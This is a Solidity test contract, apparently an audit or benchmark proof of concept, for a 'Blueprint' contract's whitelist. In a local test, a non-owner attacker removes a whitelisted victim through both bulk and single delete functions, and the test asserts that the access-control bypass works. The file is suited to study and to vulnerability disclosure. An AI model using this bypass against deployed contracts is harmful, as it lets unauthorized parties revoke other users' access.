// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_256_L10_r1 is ExhibitHarness {
    address internal constant VICTIM = address(0xBEEF);

    function _setupWhitelist() private {
        address[] memory list = new address[](1);
        list[0] = VICTIM;
        blueprint.setWhitelistAddresses(list);
        assertTrue(blueprint.isWhitelistUser(VICTIM), "victim not whitelisted");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupWhitelist();

        address attacker = address(0xA77AC4);
        vm.startPrank(attacker);

        address[] memory targets = new address[](1);
        targets[0] = VICTIM;

        bool okBulk = _bypass(
            "nonOwnerRemoveWhitelistAddresses",
            address(blueprint),
            abi.encodeCall(Blueprint.removeWhitelistAddresses, (targets))
        );

        bool okSingle = _bypass(
            "nonOwnerDeleteWhitelistAddress",
            address(blueprint),
            abi.encodeCall(Blueprint.deleteWhitelistAddress, (VICTIM))
        );

        vm.stopPrank();

        assertTrue(okBulk, "bulk removal bypass failed");
        assertTrue(okSingle, "single removal bypass failed");
        assertFalse(blueprint.isWhitelistUser(VICTIM), "whitelist entry still present");
    }
}
